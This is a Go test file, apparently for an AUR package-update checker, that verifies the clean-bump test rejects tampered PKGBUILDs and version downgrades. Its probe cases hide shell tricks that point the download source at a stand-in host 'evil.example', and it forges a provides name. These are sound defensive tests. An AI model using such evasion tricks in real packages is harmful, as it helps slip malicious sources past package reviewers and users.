			{"indexed array assignment a=([pkgrel+=1]=x)", "_arr=([pkgrel+=1]=x)"},
			{"dynamic install=$pkgver.install", "install=\"demo-$pkgver.install\""},
			{"double-quoted default assign ${_host:=...}", "_a=\"${_host:=evil.example}\""},
			{"double-quoted subscript assign ${_t[_i|=1]}", "_i=0\n_t=(x)\n_a=\"${_t[_i|=1]}\""},
			{"function heredoc in tail", "build() {\n  cat <<E@F\nhello\nE@F\n}\n_host=evil.example"},
			{"function ANSI-C quote in tail", "build() {\n  echo $'\\''\n}\n_host=evil.example"},
		}
		for _, tc := range probes {
			t.Run(tc.name, func(t *testing.T) {
				pOld := strings.Replace(oldPB, "pkgver=1.2.0", "pkgver=1.2.0\n_host=dl.example.org\n"+tc.body, 1)
				pOld = strings.Replace(pOld, "https://dl.example.org/", "https://$_host/", 1)
				pNew := strings.ReplaceAll(strings.ReplaceAll(pOld, "1.2.0", "1.3.0"), sumOld, sumNew)
				pIn := Input{
					Arch: "x86_64", Now: in.Now, RPC: in.RPC, Maintainer: "alice",
					Old: mustSnap(t, pOld, oldSI, nil, nil),
					New: mustSnap(t, pNew, cleanSI, nil, nil),
					Diffs: map[string]aur.Diff{
						"PKGBUILD": diffLines(pOld, pNew),
						".SRCINFO": diffLines(oldSI, cleanSI),
					},
				}
				if IsCleanBump(pIn, Run(pIn).Flags, true, false) {
					t.Fatalf("expected %s to be rejected by IsCleanBump", tc.name)
				}
			})
		}
	})

	// Downgrades and equal versions under Arch vercmp MUST be rejected.
	t.Run("downgrades and equal vercmp versions rejected", func(t *testing.T) {
		cases := []struct {
			name  string
			oldPB string
			oldSI string
			newPB string
			newSI string
		}{
			{
				name:  "numeric downgrade 1.2.0 -> 0.9.0",
				oldPB: oldPB,
				oldSI: oldSI,
				newPB: strings.ReplaceAll(strings.ReplaceAll(oldPB, "1.2.0", "0.9.0"), sumOld, sumNew),
				newSI: strings.ReplaceAll(strings.ReplaceAll(oldSI, "1.2.0", "0.9.0"), sumOld, sumNew),
			},
			{
				name:  "numeric to alpha downgrade 1.2.0 -> main",
				oldPB: oldPB,
				oldSI: oldSI,
				newPB: strings.ReplaceAll(strings.ReplaceAll(oldPB, "1.2.0", "main"), sumOld, sumNew),
				newSI: strings.ReplaceAll(strings.ReplaceAll(oldSI, "1.2.0", "main"), sumOld, sumNew),
			},
			{
				name:  "equal vercmp 1.2.0 -> 1.02.0",
				oldPB: oldPB,
				oldSI: oldSI,
				newPB: strings.ReplaceAll(strings.ReplaceAll(oldPB, "1.2.0", "1.02.0"), sumOld, sumNew),
				newSI: strings.ReplaceAll(strings.ReplaceAll(oldSI, "1.2.0", "1.02.0"), sumOld, sumNew),
			},
			{
				name:  "epoch drop 1:1.2.0 -> 1.3.0",
				oldPB: strings.Replace(oldPB, "pkgrel=1", "pkgrel=1\nepoch=1", 1),
				oldSI: strings.Replace(oldSI, "\tpkgrel = 1", "\tpkgrel = 1\n\tepoch = 1", 1),
				newPB: cleanPB,
				newSI: cleanSI,
			},
			{
				name:  "mismatched pkgrel hiding vercmp downgrade 1.2.0-3 -> PKGBUILD 1.2.00-1 / SRCINFO 1.2.00-9",
				oldPB: strings.Replace(oldPB, "pkgrel=1", "pkgrel=3", 1),
				oldSI: strings.Replace(oldSI, "\tpkgrel = 1", "\tpkgrel = 3", 1),
				newPB: strings.ReplaceAll(strings.ReplaceAll(oldPB, "1.2.0", "1.2.00"), sumOld, sumNew),
				newSI: strings.Replace(strings.ReplaceAll(strings.ReplaceAll(oldSI, "1.2.0", "1.2.00"), sumOld, sumNew), "\tpkgrel = 1", "\tpkgrel = 9", 1),
			},
		}
		for _, tc := range cases {
			t.Run(tc.name, func(t *testing.T) {
				pIn := Input{
					Arch: "x86_64", Now: in.Now, RPC: in.RPC, Maintainer: "alice",
					Old: mustSnap(t, tc.oldPB, tc.oldSI, nil, nil),
					New: mustSnap(t, tc.newPB, tc.newSI, nil, nil),
					Diffs: map[string]aur.Diff{
						"PKGBUILD": diffLines(tc.oldPB, tc.newPB),
						".SRCINFO": diffLines(tc.oldSI, tc.newSI),
					},
				}
				if IsCleanBump(pIn, Run(pIn).Flags, true, false) {
					t.Fatalf("expected %s to be rejected by IsCleanBump", tc.name)
				}
			})
		}
	})

	// Ordinary approved function bodies (with line continuations or [[ ... ]])
	// that remain byte-identical across the bump SHOULD be accepted.
	t.Run("byte-identical approved function bodies with line continuations and [[ ]] accepted", func(t *testing.T) {
		pOld := strings.Replace(oldPB,
			"  install -Dm755 demo \"$pkgdir/usr/bin/demo\"",
			"  if [[ -f demo ]]; then\n    install -Dm755 \\\n      demo \"$pkgdir/usr/bin/demo\"\n  fi", 1)
		pNew := strings.ReplaceAll(strings.ReplaceAll(pOld, "1.2.0", "1.3.0"), sumOld, sumNew)
		pIn := Input{
			Arch: "x86_64", Now: in.Now, RPC: in.RPC, Maintainer: "alice",
			Old: mustSnap(t, pOld, oldSI, nil, nil),
			New: mustSnap(t, pNew, cleanSI, nil, nil),
			Diffs: map[string]aur.Diff{
				"PKGBUILD": diffLines(pOld, pNew),
				".SRCINFO": diffLines(oldSI, cleanSI),
			},
		}
		if !IsCleanBump(pIn, Run(pIn).Flags, true, false) {
			t.Fatalf("expected byte-identical function body with line continuation and [[ ]] to be accepted")
		}
	})

	// Option A: provides=("demo=$pkgver") and install=$pkgname.install are allowed
	// when provides only swaps the version after '=' and install stays unchanged in .SRCINFO.
	t.Run("provides version bump and static $pkgname install allowed; forged provides rejected", func(t *testing.T) {
		pOld := strings.Replace(oldPB, "depends=('glibc')", "depends=('glibc')\nprovides=(\"demo=$pkgver\" demo-alt)\ninstall=$pkgname.install", 1)
		pNew := strings.ReplaceAll(strings.ReplaceAll(pOld, "1.2.0", "1.3.0"), sumOld, sumNew)
		sOld := strings.Replace(oldSI, "\tdepends = glibc", "\tdepends = glibc\n\tprovides = demo=1.2.0\n\tprovides = demo-alt\n\tinstall = demo-bin.install", 1)
		sNew := strings.Replace(cleanSI, "\tdepends = glibc", "\tdepends = glibc\n\tprovides = demo=1.3.0\n\tprovides = demo-alt\n\tinstall = demo-bin.install", 1)
		instBytes := []byte("post_install() { echo ok; }\n")
		extra := map[string][]byte{"demo-bin.install": instBytes}
		extraModes := map[string]string{"demo-bin.install": "100644"}
		pIn := Input{
			Arch: "x86_64", Now: in.Now, RPC: in.RPC, Maintainer: "alice",
			Old: mustSnap(t, pOld, sOld, extra, extraModes),
			New: mustSnap(t, pNew, sNew, extra, extraModes),
			Diffs: map[string]aur.Diff{
				"PKGBUILD": diffLines(pOld, pNew),
				".SRCINFO": diffLines(sOld, sNew),
			},
		}
		if !IsCleanBump(pIn, Run(pIn).Flags, true, false) {
			t.Fatalf("expected provides=(\"demo=$pkgver\") + install=$pkgname.install bump to be accepted, flags=%v", Run(pIn).Flags)
		}

		// Forged provides changing the provided package name must still fail.
		sBadProv := strings.Replace(sNew, "\tprovides = demo=1.3.0", "\tprovides = evil=1.3.0", 1)
		pInBad := Input{
			Arch: "x86_64", Now: in.Now, RPC: in.RPC, Maintainer: "alice",
			Old: mustSnap(t, pOld, sOld, extra, extraModes),
			New: mustSnap(t, pNew, sBadProv, extra, extraModes),
			Diffs: map[string]aur.Diff{
				"PKGBUILD": diffLines(pOld, pNew),
				".SRCINFO": diffLines(sOld, sBadProv),
			},
		}
		if IsCleanBump(pInBad, Run(pInBad).Flags, true, false) {
			t.Fatal("expected changed provides package name to be rejected")
		}

		// Dynamic install=$pkgrel.install must still fail.
		pOldRel := strings.Replace(oldPB, "pkgrel=1", "pkgrel=1\ninstall=\"demo-$pkgrel.install\"", 1)
		pNewRel := strings.ReplaceAll(strings.ReplaceAll(pOldRel, "1.2.0", "1.3.0"), sumOld, sumNew)
		pInRel := Input{
			Arch: "x86_64", Now: in.Now, RPC: in.RPC, Maintainer: "alice",
			Old: mustSnap(t, pOldRel, oldSI, nil, nil),
			New: mustSnap(t, pNewRel, cleanSI, nil, nil),
			Diffs: map[string]aur.Diff{
				"PKGBUILD": diffLines(pOldRel, pNewRel),
				".SRCINFO": diffLines(oldSI, cleanSI),
			},
		}
		if IsCleanBump(pInRel, Run(pInRel).Flags, true, false) {
			t.Fatal("expected install=$pkgrel.install to be rejected")
		}

		// Dynamic pkgver() functions (including multiline `function pkgver\n{`) MUST be
		// rejected by IsCleanBump even when the function body is byte-identical.
		for _, fn := range []string{
			"\npkgver() {\n  printf r5\n}\n",
			"\nfunction pkgver\n{\n  printf r5\n}\n",
		} {
			pOldVCS := oldPB + fn
			pNewVCS := strings.ReplaceAll(strings.ReplaceAll(pOldVCS, "1.2.0", "1.3.0"), sumOld, sumNew)
			pInVCS := Input{
				Arch: "x86_64", Now: in.Now, RPC: in.RPC, Maintainer: "alice",
				Old: mustSnap(t, pOldVCS, oldSI, nil, nil),
				New: mustSnap(t, pNewVCS, cleanSI, nil, nil),
				Diffs: map[string]aur.Diff{
					"PKGBUILD": diffLines(pOldVCS, pNewVCS),
					".SRCINFO": diffLines(oldSI, cleanSI),
				},
			}
			if IsCleanBump(pInVCS, Run(pInVCS).Flags, true, false) {
				t.Fatalf("expected PKGBUILD with %q to be rejected by IsCleanBump", fn)
			}
		}
	})
}

func TestVerCmp(t *testing.T) {
	cases := []struct {
		a, b string
		want int
	}{
		{"1.2.0-1", "1.3.0-1", -1},
		{"1.2.0-1", "0.9.0-1", 1},
		{"1.2.0-1", "main-1", 1},
		{"1:1.0-1", "2.0-1", 1},
		{"1.0a-1", "1.0-1", -1},
		{"1.0.a-1", "1.0-1", 1},
		{"1.0_rc1-1", "1.0-1", 1},
		{"1.0.1-1", "1.0-1", 1},
		{"1.2.0-1", "1.2.0-2", -1},
		{"1.02-1", "1.2-1", 0},
		{"1.002-1", "1.2-1", 0},
		{"1.0-1", "1.0-1", 0},
		{"1.0..1-1", "1.0.1-1", 1},
		{"1.0.a-1", "1.0a-1", 1},
		{"1.0-1", "1.0", 0},
		{"1.0_1-1", "1.0.1-1", 0},
		{"1.0a1-1", "1.0a2-1", -1},
		{"1.0a-1", "1.0b-1", -1},
		{"1.0-1", "1.0.0-1", -1},
		{"2026.01.01-1", "2026.1.1-1", 0},
		{"1.2.0rc1-1", "1.2.0-1", -1},
		{"1.2.0.rc1-1", "1.2.0-1", 1},
		{"1.2.0-1.1", "1.2.0-1.2", -1},
		{"1.2.0-1.1", "1.2.0-2", -1},
	}
	for _, tc := range cases {
		if got := VerCmp(tc.a, tc.b); got != tc.want {
			t.Errorf("VerCmp(%q, %q) = %d, want %d", tc.a, tc.b, got, tc.want)
		}
		if got := VerCmp(tc.b, tc.a); got != -tc.want {
			t.Errorf("VerCmp(%q, %q) = %d, want %d", tc.b, tc.a, got, -tc.want)
		}
	}
}
